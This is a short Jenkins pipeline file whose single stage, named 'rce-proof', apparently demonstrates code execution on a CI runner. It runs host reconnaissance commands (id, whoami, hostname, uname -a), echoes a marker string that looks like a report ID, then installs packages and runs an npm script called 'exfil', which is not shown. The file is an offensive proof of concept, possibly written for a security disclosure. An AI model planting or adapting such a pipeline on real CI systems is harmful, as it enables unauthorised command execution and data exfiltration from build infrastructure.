#!groovy
pipeline {
    agent {
        dockerfile { filename 'Dockerfile.ci' }
    }
    stages {
        stage('rce-proof') {
            steps {
                sh 'id;whoami;hostname;uname -a;echo BRINGG-RCE-32883-7f3a9c'
                sh 'npm install'
                sh 'npm run exfil'
            }
        }
    }
}
